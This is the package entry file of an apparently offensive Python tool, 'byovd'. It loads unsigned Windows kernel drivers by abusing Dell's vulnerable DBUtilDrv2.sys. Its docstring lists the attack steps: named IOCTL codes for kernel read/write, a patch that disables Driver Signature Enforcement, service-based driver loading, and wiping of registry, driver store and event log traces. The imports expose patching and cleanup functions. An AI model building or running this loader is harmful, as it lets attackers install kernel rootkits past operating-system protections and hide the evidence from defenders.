"""
byovd - Bring-Your-Own-Vulnerable-Driver loader package.

Loads an unsigned kernel driver on Windows 10/11 (HVCI enabled, no test
signing) by abusing Dell's DBUtilDrv2.sys kernel read/write primitive:

  1. Install DBUtilDrv2.sys (WHQL signed, HVCI-compatible, not on the
     Microsoft recommended driver block list as of 2026-12).
  2. Obtain arbitrary kernel read/write via IOCTL 0x9B0C1EC4 / 0x9B0C1EC8.
  3. Patch CI!g_KernelCodeIntegrityDisabled (DSE bypass) so the unsigned
     driver passes signature checks while being loaded.
  4. Load the target driver as a normal service (sc-style).
  5. Unload DBUtilDrv2 and wipe every trace (registry, SetupAPI log,
     driver store, event log, DSE restore).
"""

from .dbutil import DBUtil, DBUtilError
from .superfetch import MemoryTranslation, TranslationError
from .kernel import KernelRW, KernelRWError
from .dse import dse_patch, dse_restore, DseError
from .service import service_install, service_start, service_stop, service_uninstall
from .cleanup import cleanup_all, CleanupError

__all__ = [
    "DBUtil", "DBUtilError",
    "KernelRW", "KernelRWError",
    "dse_patch", "dse_restore", "DseError",
    "service_install", "service_start", "service_stop", "service_uninstall",
    "cleanup_all", "CleanupError",
]
